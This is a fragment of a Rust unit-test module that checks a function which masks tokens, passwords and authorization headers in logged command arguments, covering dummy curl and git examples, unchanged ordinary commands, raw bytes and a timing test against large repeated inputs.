                &["sh", "-c", "x --token *** --verbose y"],
            ),
            (
                &["curl", "-H", "Authorization: Bearer abc", "https://a/b"],
                &["curl", "-H", "Authorization: ***", "https://a/b"],
            ),
            (
                &["git", "clone", "https://me:pw@host/repo.git"],
                &["git", "clone", "https://***@host/repo.git"],
            ),
            (
                &["x", "--token", "--verbose"],
                &["x", "--token", "--verbose"],
            ),
            (&["curl", "-u", "me:pw"], &["curl", "-u", "me:***"]),
            // As asked for, although mkdir has no password.
            (&["mkdir", "-p", "a/b"], &["mkdir", "-p", "***"]),
        ] {
            assert_eq!(mask(argv), expected);
        }
    }

    #[test]
    fn evt05_ordinary_commands_are_unchanged() {
        for argv in [
            &["git", "commit", "-m", "Fix the parser for nested lists"][..],
            &[
                "cargo",
                "build",
                "--release",
                "--target",
                "x86_64-unknown-linux-gnu",
            ],
            &[
                "gcc",
                "-I/usr/include/x86_64-linux-gnu",
                "-O2",
                "-o",
                "main.o",
                "main.c",
            ],
            &[
                "node",
                "/home/a/proj/node_modules/.bin/webpack-dev-server",
                "--port=8080",
            ],
            &["python3", "-c", "import os, sys; print(os.getcwd())"],
            &[
                "curl",
                "https://registry.npmjs.org/@scope/pkg/-/pkg-1.2.3.tgz",
            ],
            &["env", "PWD=/home/a", "RUST_BACKTRACE=1", "make"],
            &[
                "ls",
                "/usr/lib64/python3.15/lib-dynload/_socket.cpython-315-x86_64-linux-gnu.so",
            ],
            &["x", "getUserByIdentifierNumberForAccounts"],
            &["", "", "a=", "=b", ":", "-", "--", "://", "\"", "\\"],
        ] {
            assert_eq!(mask(argv), argv);
        }
    }

    #[test]
    fn evt05_bytes_that_are_no_text() {
        let argv = [
            RawBytes(b"a\xff\xfe".to_vec()),
            RawBytes(b"TOKEN=\xff\xfe".to_vec()),
        ];
        let (out, found) = mask_argv(&argv);
        assert!(found);
        assert_eq!(out[0], argv[0]);
        assert_eq!(out[1].0, b"TOKEN=***");
    }

    /// Found by fuzzing.
    #[test]
    fn evt05_what_is_masked_already_is_no_finding() {
        for argv in [&["KEY=***"][..], &["x", "--token", "***"]] {
            assert_eq!(mask(argv), argv);
        }
        assert_eq!(mask(&["KEY=***", "KEY=abc"]), ["KEY=***", "KEY=***"]);
    }

    /// SEC-19: the agent chooses the input, up to 4 KiB at a time.
    #[test]
    fn evt05_hostile_input_is_cheap() {
        let start = std::time::Instant::now();
        for unit in [
            "key=", "key:", "://", "-p ", "\"", "\\\"", "bearer ", "a:", "ghp_", "- ",
        ] {
            let text = unit.repeat(4096 / unit.len());
            for shell in [&["sh", "-c"][..], &[]] {
                let mut argv = shell.to_vec();
                argv.push(&text);
                mask(&argv);
            }
        }
        assert!(start.elapsed().as_secs() < 2, "{:?}", start.elapsed());
    }
}
